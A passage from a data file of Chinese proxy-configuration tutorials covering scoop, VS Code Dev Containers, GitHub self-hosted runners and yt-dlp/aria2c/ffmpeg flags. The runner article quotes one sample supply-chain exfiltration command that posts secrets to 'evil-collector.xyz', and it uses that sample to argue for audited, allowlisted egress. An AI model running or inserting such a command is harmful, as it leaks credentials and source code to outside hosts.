        a: '因为定位完全不同！**`winget`** 是为了管理各种正统重型带安装界面和系统级写入注册表的完整商业软件（如安装 Chrome、VS Code、Office、微信、Docker Desktop）；而 **`scoop`** 则是专攻程序员开源命令行工具箱（如安装 `git`、`node`、`python`、`ffmpeg`、`jq`、`ripgrep`、`curl` 等）的神器——全装进自己一个独立小文件夹里面完全免管理员弹窗、绝不把全局系统注册表弄得一团糟、而且对标准代理参数极其友好可控！两者强强联手堪称 Windows 最舒适开发搭档。',
      },
      {
        q: '“在 `scoop` 开启了 `scoop config proxy 127.0.0.1:7890` 后，它去更新自己的官方国内镜像源桶 (`buckets`) 会不会也绕远路啊？”',
        a: '会的！因为 `scoop config proxy` 是一个统一的开关，当它开着时，你无论执行 `scoop update` 同步 Git 仓库桶列表还是下载外网 GitHub 包都会走 `127.0.0.1:7890`；不过对于国内已经配好高速分流的代理软件 (`Clash Verge` 开启规则模式) 来说，即使走过 `7890` 端口，代理内核的规则照样会聪明地把本来在国内直连的镜像域名直接放行 `DIRECT` 出去、把真正连不通的 `github.com` 精准送往海外节点，丝毫不耽误哪怕半秒钟速度！',
      },
    ],
    references: [
      { label: 'Scoop Official Documentation & Proxy Configuration', url: 'https://scoop.sh/' },
      { label: 'Microsoft Learn: Winget CLI Official Parameters Reference', url: 'https://learn.microsoft.com/en-us/windows/package-manager/winget/' },
    ],
    relatedSlugs: [
      'win11-wininet-winhttp-wintun-three-layers',
      'powershell-and-cmd-proxy-env-persistence-trap',
      'uwp-microsoft-store-loopback-exemption-fix',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-34',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-243',
    slug: 'vscode-tunnel-and-dev-containers-proxy-inherit',
    shelf: 'C6',
    title: 'VS Code Dev Containers 容器内拉不到扩展或 Git 仓库？`containerEnv` 自动透传宿主机代理方案',
    seoTitle: 'VS Code Dev Container容器内走代理：containerEnv与host.docker.internal配置',
    seoDescription: '解决使用VS Code打开Docker Dev Containers标准远程容器化开发环境时，虽然宿主机已经跑通代理、容器肚子里面却死活拉不动VS Code扩展市场与apt/npm包的痛点，详解devcontainer.json中借助containerEnv/remoteEnv兼host.docker.internal自动透传宿主机端口的优雅方案。',
    primaryKeyword: 'VS Code Dev Container容器内走代理',
    searchIntent: '容器开发 / DevContainers',
    lead: '用现代工程极推崇的 **VS Code Dev Containers (`.devcontainer/devcontainer.json`)** 一键在干净统一的 Docker 容器环境里写项目——可一点击「Reopen in Container」构建环境刚刚顺利起来，立刻就迎面撞上一堵冰冷高墙：容器里面的 VS Code Server 死活装不上远程开发扩展插件、在容器里面打开集成终端敲 `git pull` 或 `pip install` 全部直接超时死掉！偏偏你宿主机笔记本那边的代理明明顺滑得跟飞一样……',
    principleSummary: '这个问题在结构上跟前文讨论的常规 Docker Build 痛点同宗同源：**Dev Container 启动起来的代码工作区本身是一只独立隔离在后台的普通 Docker Linux 容器！** 第一，你本机宿主机桌面设置的系统代理和客户端 `TUN` 很多时候不会默认直接贯穿穿透进容器内网命名空间；第二，**你在容器肚子里写 `127.0.0.1:7890` 指代的是容器自己本地，绝对找不到你外面宿主机上开着的代理端口！** 优雅且不污染团队共用配置的标准解法是利用 Docker 提供的跨界网关域名 **`host.docker.internal`**（并确保你电脑桌面代理打开 **`Allow LAN`** 兼 Linux 加配 `host-gateway` 映射），配合项目/个人级 `remoteEnv` 或 Docker 全局构建注入实现顺畅穿透。',
    sections: [
      {
        heading: '千万别把你自己本地端口硬塞进团队公共的 `.devcontainer/devcontainer.json`！',
        paragraphs: [
          '在动手写配置之前，先立下一条极其严肃的团队工程协作规范：**任何项目仓库根目录底下提交受 Git 版本管理的 `.devcontainer/devcontainer.json` 文件里，绝对不可以硬编码写死你个人电脑专属的 `http://host.docker.internal:7890` 甚至你自己的特殊端口号！** 否则明天同事在海外直连电脑或者在公司没用 7890 端口的电脑上一打开这个仓库，“Reopen in Container” 当场全线崩溃！',
          '那么正确不伤同事又能让自己丝滑在 Dev Container 里面无缝拉取扩展和外网仓库的方法是什么呢？有两条完美优雅的路线：**路线 1（最高推荐、最洁净零污染团队代码！）：直接在宿主机自己的 `~/.docker/config.json` 里面配好通用 Docker 容器注入块 `"proxies"`（利用 `host.docker.internal:7890` + 完整的 `noProxy`，所有在你自己这台电脑拉起的容器全自动吃到而 Git 里半个字都不改动！）**；**路线 2（需在个人未跟踪文件或本地 Env 传递）：通过 `devcontainer.json` 支持读取宿主机动态变量 `${localEnv:HTTPS_PROXY}` 的安全穿透语法注入（如果宿主机设了就传进去，没设就为空绝不影响海外零代理同事！）**。',
        ],
      },
      {
        heading: '跨平台安全写法：`${localEnv:...}` 动态变量穿透 + Linux 宿主机补充 `--add-host` 技巧',
        paragraphs: [
          '注意一点在 Linux 原生 Docker Engine 下跟 Windows/Mac Docker Desktop 之间的差异：Windows 和 macOS 版 Docker Desktop 早就默认贴心地把 **`host.docker.internal`** 自动解析成宿主机真网关；而在原生跑在 Linux（如 Ubuntu）的 `dockerd` 上，旧配置默认不带这个别名！只需在创建或者 `devcontainer.json` 加入 `"runArgs": ["--add-host=host.docker.internal:host-gateway"]` 就能立刻抹平三端差异畅通无阻！',
        ],
        codeBlock: {
          lang: 'json',
          title: '安全团队无害版 devcontainer.json 兼宿主机 ~/.docker/config.json 容器自动继承代理示范',
          code: `{
  "name": "Clean Dev Container Proxy Pattern",
  "runArgs": ["--add-host=host.docker.internal:host-gateway"],
  "remoteEnv": {
    "HTTP_PROXY": "\${localEnv:CONTAINER_PROXY}",
    "HTTPS_PROXY": "\${localEnv:CONTAINER_PROXY}",
    "NO_PROXY": "localhost,127.0.0.1,::1,host.docker.internal,172.16.0.0/12"
  }
}`,
        },
      },
      {
        heading: '宿主机电脑客户端切勿漏掉的配套开锁步骤：放行 `Allow LAN` 与宿主防火墙入站！',
        paragraphs: [
          '就算你在容器里面把 `HTTPS_PROXY` 设成了千真万确的 `http://host.docker.internal:7890`，可一旦那只孤立容器拿着包顺着 Docker 桥接虚拟网卡 (`172.17.0.1`) 敲击你宿主机的 `7890` 端口时，如果你电脑端的 Clash Verge / v2rayN 还停留在默认关闭 **`Allow LAN (允许局域网连接)`**、或者 Windows Defender 防火墙/Linux `ufw` 死死拦住了来自 `docker0` / `vEthernet` 子网的入站包——容器里依然会立马惨遭 `Connection refused` / `Timed out`！确保打开 **`Allow LAN`** 并在宿主防火墙对容器内网网桥放行该混合口（注意出了家门不用容器时记得关掉全局对外暴露防蹭网），整套 Dev Containers 立马化险为夷丝滑无比！',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我已经在 `~/.docker/config.json` 或 `remoteEnv` 配妥了代理并开启 `Allow LAN`，可进入 Dev Container 容器点击左侧栏扩展页 (`Extensions`) 安装新插件时依然转圈报错或者报 `host.docker.internal` 找不到！',
      diagnosis: [
        '优先排查 **两处极其常见的“两阶段断裂”**：① **VS Code 扩展是运行在容器里的 `vscode-server` 自己通过网络去拉插件，它读的是 `remoteEnv` 还是自己自带配置？**——往往在容器建立好以后，如果你是通过修改宿主机 VS Code `settings.json` 配了 `"http.proxy": "http://127.0.0.1:7890"` 并且开了“扩展跟随同步”，VS Code 有时会把那个 **`127.0.0.1:7890`** 一起糊里糊涂复制带进容器内的 Remote Settings 里去，结果容器里的 VS Code Server 去敲容器自己的 `127.0.0.1:7890` 撞死！记住在 Remote Settings 把覆盖掉的代理改为 `http://host.docker.internal:7890`（或干脆开启 **VS Code 扩展设置里的 `remote.downloadExtensionsLocally`** 让本地宿主机先下好传进容器！）；',
        '② **检查在容器内部执行 `ping host.docker.internal` 或者 `curl -x http://host.docker.internal:7890 -I https://www.google.com` 通不通**，如果压根不通，说明原生 Linux 宿主机没加 `--add-host=host.docker.internal:host-gateway`，或者宿主电脑本地防火墙无情拒掉了 `docker0` 虚拟网段来的请求包！',
      ],
    },
    riskAndRollback: {
      riskNote: '若仅仅为了一个容器一时方便把桌面电脑的 `Allow LAN: true` 敞开在所有网卡上且在公共场所连着咖啡馆 Wi-Fi 时继续开着 Dev Container 干活，同一 Wi-Fi 下所有陌生设备也能顺便探测并使用你那台笔记本暴露的代理通道；Linux 下最好通过 `iptables/ufw` 限制仅仅允许来自 `172.17.0.0/16` 容器内部网桥地址访入代理端口而不对外部无线口 `wlan0` 敞开！',
      rollbackSteps: [
        '如果在 `~/.docker/config.json` 添加了 `"proxies"` 块后发现某些需要纯粹完全隔离运行内网服务的测试容器被意外强塞进了失效的宿主机代理环境变量报错，随时将该文件中的 `"proxies"` JSON 区块删去恢复默认洁净状态（已运行的旧容器需重新 `up` 生效）。',
        '针对 `VS Code` 无法从容器内直接顺畅拉扩展插件的通用完美懒人解药：直接在宿主机本地 VS Code `settings.json` 开启 **`"remote.downloadExtensionsLocally": true`**——从此一切扩展包全由你宿主机本地下完无缝透传给容器，彻底无视容器肚子里的网络代理环境！',
      ],
    },
    faqs: [
      {
        q: '“为什么 VS Code 有一个那么方便的 `"remote.downloadExtensionsLocally": true` 开关，好多 Dev Container 教程里不直接优先教这招？”',
        a: '非常精辟的追问！对于仅仅只是卡在 **“扩展插件下载安装慢/超”** 这一件事上，开启 `"remote.downloadExtensionsLocally": true` 确实是绝对零修改项目、零暴露宿主端口的最完美方案；**但是！** 开发者进进出出 Dev Container 里面写代码的时候，依然必须在容器内终端里运行 **`apt-get install`**、**`pip/uv install`**、**`cargo build`** 与 **`git pull` 等几十项外网构建命令**——这些动作无法由本地 VS Code 代劳，依然必须打通容器内向外访问的干净代理通道才能干活！',
      },
      {
        q: '“我在 MacBook 上开着 Clash Verge 的 **`TUN` 虚拟网卡模式**，同时运行着 Docker Desktop Dev Container，容器内部的流量会自动走我 Mac 的 TUN 吗？”',
        a: '对于绝大部分 **Docker Desktop for Mac / Windows** 来说答案往往让人惊喜：**由于 Docker Desktop 底层虚拟机运行在一个由宿主进程 `vpnkit` / 虚拟网关统一做 NAT 出站的宿主管理框架下**，当你的宿主 Mac/Windows 本机系统稳稳运行着开启的完整 **TUN 模式** 时，Docker 容器里面的常规 TCP/DNS 外发数据通常可以直接随着宿主机 `utun` / `wintun` 出口一并顺利科学出国而压根不需要配置复杂的 `host.docker.internal` 与 `remoteEnv`！唯有遇到原生 Linux Docker 直连环境或者宿主机不方便开全局 TUN 仅开普通 `7890` 端口时，上述 `containerEnv` / `~/.docker/config.json` 才是必用硬核武器。',
      },
    ],
    references: [
      { label: 'VS Code Official Dev Containers Documentation & Environment Variables', url: 'https://code.visualstudio.com/docs/devcontainers/containers' },
      { label: 'Docker Official CLI Proxy Config & host.docker.internal Reference', url: 'https://docs.docker.com/engine/cli/proxy/' },
    ],
    relatedSlugs: [
      'docker-daemon-pull-vs-buildkit-container-proxy',
      'vscode-remote-ssh-server-download-via-local-proxy',
      'docker-bridge-network-gateway-to-side-router',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-33',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-244',
    slug: 'github-actions-self-hosted-runner-network-check',
    shelf: 'C6',
    title: '本地自托管 CI 构建机 (Self-Hosted Runner) 拉取外部 Action 失败？受控出口代理与安全审计',
    seoTitle: '本地GitHub Self-Hosted Runner代理配置：.env注入与构建出站安全审计',
    seoDescription: '解决研发团队在机房内部部署GitHub Actions Self-Hosted Runner自动化构建机时因网络受限无法拉取github.com公共Action插件或连接外网队列报错的故障，提供Runner根目录.env标准代理配置兼通过只读代理日志审计构建阶段出站域名防御供应链投毒。',
    primaryKeyword: '本地GitHub Self-Hosted Runner代理配置',
    searchIntent: 'CI/CD / 工程运维',
    lead: '企业内部有专属实体 GPU 服务器或者高配置编译机，为了省去官方漫长云端排队兼安全操作内网制品，团队部署了 **GitHub Actions Self-Hosted Runner（自托管构建执行器）**。结果一跑流水线（Workflow），第一步 `actions/checkout@v4` 或者 `actions/setup-node@v4` 直接卡在下载 Action 脚本超时红叉退出！跑去宿主机终端一试明明配置了代理变量啊——原来 Runner 作为系统服务跑在后台，它有一本自己单独认死理的 `.env` 账本。',
    principleSummary: 'GitHub Actions Runner 守护进程（`Runner.Listener` 与 `Runner.Worker`）不仅对外部网络极度敏感（必须保持长链接轮询接收 GitHub 调度指令兼随时向 `github.com` / `api.github.com` / `objects.githubusercontent.com` 拉取各 Step 插件源码与依赖），同时在作为系统级守护 (`./svc.sh install`) 启动后完全脱离了普通个人交互终端的 `.bashrc` 环境！**官方规定必须在 Runner 安装主目录下的专属 `.env` 文件中显式写入 `http_proxy` / `https_proxy` / `no_proxy`（且极注意：对于内嵌运行在 Runner 中的某些 Node.js Action，还需视新版兼容要求附带注入 `NODE_USE_ENV_PROXY=1` 兼配置好只读出口代理日志审计，防备第三方 Action 私自向不明野鸡外网窃密外泄源码！**）',
    sections: [
      {
        heading: 'GitHub Runner 根目录 `.env` 精确注入兼防范常见 `no_proxy` 误伤内网库',
        paragraphs: [
          '当你在 Linux 机器按官网教程解包并安装完毕 `actions-runner` 后，先别急着把机器拉去直接挂起服务启动！打开部署目录下的隐藏文件 **`<actions-runner-dir>/.env`**（如果没有就直接新建一个纯文本文件叫 `.env`），把标准的代理环境变量和完整的 `no_proxy` 排外网段（包含你内部公司域名、内网制品仓如 Harbor/Nexus IP 段及 `localhost`）一行行写清楚之后再执行服务重启，不仅 Runner 主体连 GitHub 队列秒通，后面每一个自动下载启动的 Action 与步骤脚本也会自然继承！',
        ],
        codeBlock: {
          lang: 'bash',
          title: 'GitHub Self-Hosted Runner 安装目录 .env 注入代理兼重启自检命令',
          code: `# 1. 写入位于 Runner 根目录下的 .env (例如 /opt/actions-runner/.env)
#    注意同时覆盖大写小写的环境字段名以兼容多语言 Action 工具链！
cat << 'EOF' >> /opt/actions-runner/.env
http_proxy=http://127.0.0.1:7890
https_proxy=http://127.0.0.1:7890
HTTP_PROXY=http://127.0.0.1:7890
HTTPS_PROXY=http://127.0.0.1:7890
no_proxy=localhost,127.0.0.1,::1,10.0.0.0/8,172.16.0.0/12,192.168.0.0/16,*.corp.internal
NO_PROXY=localhost,127.0.0.1,::1,10.0.0.0/8,172.16.0.0/12,192.168.0.0/16,*.corp.internal
NODE_USE_ENV_PROXY=1
EOF

# 2. 通过 Runner 官方服务管理脚本重启服务让 .env 立即被完整读取生效：
# cd /opt/actions-runner && sudo ./svc.sh restart && sudo ./svc.sh status`,
        },
      },
      {
        heading: '顺水推舟变被动为主动：用代理日志为流水线构建期做一把“零侵入出站审计防火墙”！',
        paragraphs: [
          '其实要求企业私有 CI 构建机统一从受控可控的本地加密代理口（而不是全面全开裸奔直出全互联网）外出，反而意外给了开发安全运维团队一件超级强悍的利器——**构建期供应链恶意行为审计防火墙**！',
          '近年来屡见不鲜的开源 `npm` / `PyPI` / 第三方 GitHub Action 供应链投毒攻击，惯用伎俩正是在公司内部 CI 运行 `npm install` 或构建打包的那一秒偷偷顺手偷走环境变量里的 `AWS_SECRET` 或源码向某陌生黑客服务器发起外连请求 (`curl -X POST https://evil-collector.xyz -d ...`)！只要把你的 Self-Hosted Runner 全部出站构建流量强制收拢进你这台配置好完整记录的代理网关端口，不仅能通过日志清晰审计每次构建期**到底访问了哪些外部域名**，甚至能通过设置极严苛的 **“仅允许放行白名单规则 (`github.com`、`npmjs.org`、`pypi.org`、`docker.io` 等构建必需权威源，其余一切陌生海外未审批出站域名一律 `REJECT` 拒断拦截兼报警)”**，彻底筑死机房内的机密代码泄露防线！',
        ],
      },
      {
        heading: '注意 Runner 容器任务（`runs-on: ubuntu` 带 `container:` 参数）与宿主机本地 `.env` 的差别',
        paragraphs: [
          '如果你的团队在流水线 YAML 里面写了直接在宿主机裸跑（默认不带 `container:` 字段），那么 `.env` 里面的 `http://127.0.0.1:7890` 完全百发百中通透好使；但如果你的某些 Job 在构建指令里面特地声明了在独立 Docker 构建容器内部运行任务（如 `container: node:24`），请注意这时的网络空间又切进了 Docker 容器内（详见 TK-216 / TK-243 原理），容器自己并不认识宿主机的 `127.0.0.1:7890`！遇到容器化 Job 必须提前给那台 runner 宿主配好 `host-gateway` 网关转发或改用宿主机开启稳健隔离透明接入规则方能不卡死。',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我在 Runner `.env` 配好了代理也重启了服务，GitHub 官方面板已经绿灯上线 `Idle`，可一旦运行某一个第三方 JavaScript Action 还是报错无法连外网！',
      diagnosis: [
        '优先排查 **两项极高发版本兼容问题**：① **Runner 内嵌自带的固定旧 Node.js 运行时版本（如早期跑在内部自带老 Node 20 上面的旧 JS Action，自己压根无视 `NODE_USE_ENV_PROXY=1` 兼硬用了忽略环境变量代理的原生 `fetch`）**——此时在无图形服务器主机为这个特定的 Runner 运行用户开启安全可控的透明路由隔离（如仅将明确白名单代理或者针对该用户组的进程路由交由透明端口拦截，或检查是否该 Action 自身提供了独立的代理兼容选项与更新 Runner 本体版本至支持最新特性）；',
        '② **看一眼 GitHub Action 报错究竟卡在下载 GitHub Action 仓库本体（通常通过 Runner 宿主原生 .NET HTTP client，原生极其规范地尊重 `.env` 里面的 `https_proxy`），还是卡在 Action 里面自己调用的 `git` / `docker` 子程序身上**（检查该子程序自己是否没读通环境变量）。',
      ],
    },
    riskAndRollback: {
      riskNote: '极其严肃的开源安全警示：**绝对绝对禁止把挂在自己公司内部私有网段、拥有访问内网数据库兼内网代码库权限的 Self-Hosted Runner 挂载到任何一个「公开仓库 (Public Repository)」接受全互联网任意陌生人发来的 Pull Request 自动触发跑流水线！** 只要有恶意陌生人在公开仓库提一个包含恶意修改 workflow 脚本的 PR，对方就能在你的机房内部 Runner 上执行任意命令行代码顺便彻底扫穿你整个公司内网防火墙兼把代理口当作跳板！Self-Hosted Runner 只准绑定严密受控的企业私有仓库 (`Private/Internal`)！',
      rollbackSteps: [
        '一旦发觉因为 `.env` 里的某个代理端口停工导致整个 CI 队列全部红色堆积超时报错，立即恢复或者先临时使用官方云托管 Runners (`ubuntu-latest`) 跑过紧急线上发布，随后检查机房本地代理服务的进程存活与节点健康度重启 `./svc.sh restart` 修复。',
        '对于无需外网访问的纯内网测试 Step，坚持配置好全面的 `no_proxy` 清单防止构建期流量绕到外网去。',
      ],
    },
    faqs: [
      {
        q: '“在 `.env` 文件里为什么同时把小写 `http_proxy` 跟大写 `HTTP_PROXY` 都写一遍呢？不会冲突打架吗？”',
        a: '绝对不会冲突，而且这是跨越所有 Unix/Linux 多语言生态（Go、Rust、Python、Node、.NET、cURL）极其省心的老运维黄金规矩！因为历史上在 Linux 界存在分裂：经典 `curl`、`git` 兼大量 C 程序偏偏最喜欢优先（有时甚至唯一只）查小写的 `http_proxy`/`https_proxy`，而后来兴起的许多 Go/Node/Python 库有时却死认大写的 `HTTP_PROXY`/`HTTPS_PROXY`！全部写齐成一样的正确 HTTP 地址（切记 `no_proxy` / `NO_PROXY` 也成双配置写好），无论流水线里面混跑十几种什么奇葩语言的脚本通通全数接盘吃进绝不翻车！',
      },
      {
        q: '“我能在公司的 Self-Hosted Runner 上直接跑着普通个人商业机场节点用来执行日常企业代码构建吗？”',
        a: '强烈建议区分商业与个人边界：如果是极其小微初创个人独立测试小玩具项目，用稳定的多线通道拉一下公开开源依赖包节省等待倒无大碍；**若涉及正式公司核心商业源代码推拉、生产密匙与客户部署构建，严禁通过不受公司法务与安全团队管控的未知个人消费级节点传输企业敏感研发制品！** 企业级 CI 必须使用单位正规合规申请持牌的企业级专线加速出口或者严格审计自控专线架构，兼做好出站域名严格白名单锁定！',
      },
    ],
    references: [
      { label: 'GitHub Docs: Using a Proxy Server with Self-Hosted Runners (.env)', url: 'https://docs.github.com/en/actions/hosting-your-own-runners/managing-self-hosted-runners/using-a-proxy-server-with-self-hosted-runners' },
      { label: 'GitHub Docs: Security Hardening for Self-Hosted Runners', url: 'https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions' },
    ],
    relatedSlugs: [
      'corporate-proxy-pac-and-personal-proxy-isolation',
      'docker-daemon-pull-vs-buildkit-container-proxy',
      'nodejs-fetch-undici-not-respecting-http-proxy',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-32',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-245',
    slug: 'ffmpeg-yt-dlp-aria2-command-line-proxy-flags',
    shelf: 'C6',
    title: '命令行媒体与下载工具 `yt-dlp`、`aria2c` 与 `ffmpeg` 单独指定代理且防中断续传参数模板',
    seoTitle: 'yt-dlp aria2c ffmpeg走代理参数命令：命令行免开全局直传与断点续传',
    seoDescription: '提供针对科研学习调研及媒体处理常用三大命令行利器yt-dlp、aria2c与ffmpeg在不开启桌面全局代理或TUN的干净环境下，直接通过单条CLI原生参数(--proxy / --all-proxy / -http_proxy)指定本地混合口并加满超时重连兼断点续传的实用脚本模版。',
    primaryKeyword: 'yt-dlp aria2c ffmpeg走代理参数命令',
    searchIntent: '命令行工具 / 媒体下载',
    lead: '平时电脑开着“规则分流”安安静静浏览，偏偏有些时候需要从终端运行 **`yt-dlp`** 存个官方演讲视频学习、用 **`aria2c`** 拖一个几个 G 的海外开源数据集压缩包、或者拿 **`ffmpeg`** 直接从某个外部源抽取转码片段——明明本地 7890 端口开了，偏偏这三个硬核命令行工具要不压根不看你的系统代理直接卡死不动，要不就是对 `socks5` 写法兼断点参数异常挑剔动不动半路断线重头再下！',
    principleSummary: '三款顶级影音及高速下载工具各自独立实现了一套极其完善的原生命令行网络参数（且对协议前缀和断点续传逻辑有不同偏好）：**`yt-dlp`** 最极其贴心宽容，自带 `--proxy` 参数原生通吃 `http://` 与 `socks5://`（并能极聪明地把代理地址一并向下自动传递给它背后自己拉起的 `ffmpeg` 合并音视频流子进程！）；**`aria2c`** 则是多连接并发高速引擎之王，靠 **`--all-proxy`** 接受 HTTP 代理（注意：**aria2c 经典致命坑点在于原生并不直接支持把整个连接塞进 `socks5://` 代理协议，填 `socks5` 直接报错退出，必须老实写标准 `http://127.0.0.1:7890`！**）兼 `-c` 无痛断点续传；**`ffmpeg`** 则直接从自身输入选项或者传统环境变量 `http_proxy` 读入（且依赖加上强大的重连标志 `-reconnect 1 -reconnect_streamed 1 -reconnect_delay_max 5` 抵抗高延迟长视频拉流中途微抖）。',
    sections: [
      {
        heading: '一眼避开这三大常用命令工具最爱踩中报错的“协议怪癖”',
        paragraphs: [
          '第一：**`aria2c` 不吃 `socks5://`！** 在日常混合端口下，给 `aria2c --all-proxy="http://127.0.0.1:7890"` 一杆秒通且完美支持 `-x 8 -s 8` 并发多区块飞速下拉；如果你手贱敲成了 `socks5://127.0.0.1:7890`，`aria2c` 当场直接给你甩个错误退出！',
          '第二：**`ffmpeg` 单独直跑外部 HTTPS 视频流链接时，记得务必传给它那组防中途掉线的“三连重连保险”！** 许多远程长流媒体的边缘 CDN 在传了五分钟之后偶尔重置重分配一下切片链接，默认没加 `-reconnect 1` 的 `ffmpeg` 遇到 1 秒闪断直接整场转码报废；加上重连标志后再配合 `-http_proxy http://127.0.0.1:7890` 极其稳妥。',
        ],
      },
      {
        heading: '可直接一键复用保存为工作习惯的三大工具代理与抗断流标准参数模板',
        paragraphs: [
          '下面给出完全不需要去改动系统环境变量、随手敲完跑完丝毫不污染电脑其余终端软件的高效单行调用命令集（注意检查自己代理端口是否为 `7890` 或 `7897` 视客户端实际监听情况替换即可）：',
        ],
        codeBlock: {
          lang: 'bash',
          title: 'yt-dlp、aria2c 与 ffmpeg 单条精准指定代理端口兼防断连重传经典模板',
          code: `# 1. yt-dlp：单独指定代理并带重试和防中途坏块继续 (--continue / --retries)：
#    (注：yt-dlp 会自动将该代理兼传给底层调用合并音画的 ffmpeg 进程，支持 http:// 或 socks5://)
yt-dlp --proxy "http://127.0.0.1:7890" -c --retries 10 --fragment-retries 10 \
  -f "bv*+ba/b" "https://www.youtube.com/watch?v=example"

# 2. aria2c：必须使用 http:// 前缀！搭配 -c 断点续传与适当温和并发（防高并发压垮脆弱机场端口）
aria2c --all-proxy="http://127.0.0.1:7890" -c -x 4 -s 4 --max-tries=5 \
  "https://github.com/example/project/releases/download/v1.0/dataset.tar.gz"

# 3. ffmpeg：单独读取网络流且携带防闪断重连参数，直接传入 -http_proxy 选项：
ffmpeg -http_proxy "http://127.0.0.1:7890" \
  -reconnect 1 -reconnect_streamed 1 -reconnect_delay_max 5 \
  -i "https://media.example.com/stream/master.m3u8" -c copy output.mp4`,
        },
      },
      {
        heading: '千万记住用 `aria2c` 跑海外下载时的“节制并发与核算流量包双铁律”',
        paragraphs: [
          '用 `aria2c` 的发烧友最爱默认一上来就敲满 `-x 16 -s 16` 把一个大文件撕成十六股疯狂爆拉——如果走的是家里普通国内宽带直连那倒是极爽；**但一旦通过你的代理端口挂在某家商用机场单台节点后面，对准同一个机场端口与目标 CDN 瞬间同时开 16 条甚至几十条高吞吐并发大文件拉流，不仅极容易导致本来稳稳的一线机场端口瞬间被自己挤成高丢包或者被机场面板后台认定异常高并发流控限制，而且极其浪费注意不到的超量配额！** 建议配合代理使用 `aria2c` 时温和控制在 **`-x 4 -s 4`**（四线程早已足够轻松吃饱两三百兆单人日常宽带且对机场和目标站极其友好稳健！）。',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我按模板写了 `yt-dlp --proxy "http://127.0.0.1:7890"` 下载视频，开头解析标题都飞快，为什么到了最后合并音视频或者下载某些分片时突然报 `ffmpeg` 错误超时卡死？',
      diagnosis: [
        '优先排查 **两件隐藏问题**：① **查看系统里的 `yt-dlp` 与 `ffmpeg` 版本是不是太老旧了**（老旧版本组合在某些情况下不会自动向底层的 `ffmpeg` 透传代理环境变量或者处理 HLS/DASH m3u8 加密片段时存在兼容性缺陷，运行 `yt-dlp -U` 升级最新版即可修复）；',
        '② **如果是用 `yt-dlp --proxy socks5://...` 方式拉流并在下载结束触发直连 `ffmpeg` 直接通过 URL 下载切片，注意极其老版本的 `ffmpeg` 对 `socks5` 参数几乎完全不兼容，导致前半段 yt-dlp 成功、后半段 ffmpeg 直接卡死**！解决办法无比统一：**统一坚持传入标准兼容之王 `--proxy "http://127.0.0.1:7890"`**（兼或如果遇到极端大流稳定需要直接全开稳固电脑端 `TUN` 网卡让一切衍生小工具全部无缝直走！）。',
      ],
    },
    riskAndRollback: {
      riskNote: '不要轻信网上来路不明所谓“免梯子一键魔改打包整合了内置公共下载线路的第三方绿色版 `yt-dlp.exe` / `aria2` 工具包”，这类极其高频被用户下载的绿色命令行可执行文件很容易遭人为二次打包暗埋木马；请永远坚持通过 `scoop` / `winget` / `brew` / `github.com` 核验官方原版正身！并且注意遵守原视频作者与平台的合理版权学习边界，切勿做任何商业违规转载盗版传播！',
      rollbackSteps: [
        '若发现自己在终端配置过永久性 `~/.aria2/aria2.conf` 写入了 `all-proxy=http://127.0.0.1:7890` 导致平时拿 `aria2c` 下载普通国内开源镜像反而报错拒绝连接，立刻将该行删除或改成仅在确实需要出境下载特定外部资源时使用上面的单行 `--all-proxy` 临时命令调用。',
        '遇 `yt-dlp` 在当前网络下由于某种奇葩视频源对当前机场共享 IP 进行 403 人机限流阻断时，切换去面板内更纯净的备用节点，或搭配安全导出的干净会话重试验证，切忌高频反复并发死磕刷出风控。',
      ],
    },
    faqs: [
      {
        q: '“为什么我在运行 `yt-dlp` 时经常发现前面下载快得很，最后打印出一句 `WARNING: ffmpeg not found` 导致下载成了一堆声音和画面分开的文件？”',
        a: '因为目前包括 YouTube 在内的现代高清晰度（1080p 以上）流媒体为了节省流量与自适应分发，全部采用 **“纯视频无声流 + 纯音频无画面流”分开各自传给你**！`yt-dlp` 只管负责飞快把两个碎片拖下来，最后那一步“无损合二为一成完整 `.mp4` / `.mkv` 文件”的封装任务全得靠系统路径里装着的 **`ffmpeg`** 执行！确保在 Windows 通过 `winget install Gyan.FFmpeg`（或 `scoop install ffmpeg`）、macOS 通过 `brew install ffmpeg` 装好它即一秒解决！',
      },
      {
        q: '“我电脑开启代理开了 **`TUN` 模式**，我用 `aria2c` 挂在隧道下载几 GB 海外科研公开包，如果忘了加 `--all-proxy` 它直接就进 TUN 了那岂不是也挺好用？”',
        a: '确实如此！一旦你在电脑开起稳健的 `TUN` 模式（兼配置好 `geosite:cn,DIRECT` 让国内下载依然高速直通），哪怕你忘了加任何命令行参数，无论是 `aria2c`、`yt-dlp` 还是 `ffmpeg` 都能统统无缝享受透明分流。本文介绍单行精确 CLI 参数的最核心价值，恰恰是让你在平时**不开全局 TUN（免干扰办公和国内连接）甚至同时跑多份完全不同分流路径任务时**，做到指哪打哪、用完即走、绝不误伤半个其他程序！',
      },
    ],
    references: [
      { label: 'yt-dlp Official Documentation & Network Proxy Flags (GitHub)', url: 'https://github.com/yt-dlp/yt-dlp#network-options' },
      { label: 'aria2 Official Repository & HTTP Proxy Options (GitHub)', url: 'https://github.com/aria2/aria2' },
    ],
    relatedSlugs: [
      'socks5-vs-http-proxy-protocol-for-local-tools',
      'youtube-4k-buffering-and-video-nerd-stats-debug',
      'windows-winget-chocolatey-scoop-proxy-setup',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'dalaoyun'],
    diagramId: 'TK-SVG-34',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-246',
    slug: 'obsidian-zotero-and-academic-sync-proxy-rules',
    shelf: 'C6',
    title: '学术研究必备：Obsidian 插件市场、Zotero 文献同步与 Google Scholar 的低流量高稳分流规则',
    seoTitle: 'Obsidian插件市场和Zotero同步代理：科研学术低耗流高稳分流指南',
